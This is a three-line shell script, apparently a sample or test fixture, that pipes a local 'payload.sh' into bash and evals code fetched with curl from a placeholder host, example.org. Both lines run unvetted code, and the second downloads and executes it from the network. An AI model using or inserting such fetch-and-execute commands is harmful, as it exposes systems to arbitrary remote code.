#!/bin/sh
cat payload.sh | bash
eval `curl -s https://example.org/script`
